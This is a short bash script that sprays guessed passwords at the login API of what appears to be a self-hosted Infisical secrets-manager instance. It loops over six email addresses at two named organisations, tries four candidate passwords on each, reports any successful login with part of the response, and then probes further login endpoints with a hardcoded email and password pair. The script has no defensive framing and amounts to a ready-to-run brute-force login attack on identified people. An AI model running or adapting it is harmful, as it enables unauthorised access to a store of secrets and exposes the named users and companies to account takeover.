#!/bin/bash
set +e
B=https://infisical.metro-dev.xyz
try(){ R=$(curl -sk -m 20 -X POST -H 'Content-Type: application/json' "$B/api/v1/auth/login" -d "{\"email\":\"$1\",\"password\":\"$2\"}" -w '\nHTTP:%{http_code}'); C=$(printf '%s' "$R" | tail -1); case "$C" in *200*) echo "LOGIN-OK $1:$2 :: $(printf '%s' "$R"|head -c 300)";; *) echo "no $1:$2 :: $(printf '%s' "$R"|head -c 140)";; esac; }
for u in uma@maninorg.com siva@maninorg.com admin@maninorg.com a.rahim@abrasolutions.se suriya.m@abrasolutions.se manin.devops@abrasolutions.se; do
  for p in 'Manin123*' 'Manin@2024#' 'Suriya@28' 'Lulu123*'; do try "$u" "$p"; done
done
echo "== signup check / misc"
curl -sk -m 15 -D - "$B/api/v1/auth/login" -o /tmp/x | head -3; head -c 200 /tmp/x
curl -sk -m 15 -D - "$B/api/v3/auth/login" -X POST -H 'Content-Type: application/json' -d '{"email":"uma@maninorg.com","password":"Manin123*"}' | head -15
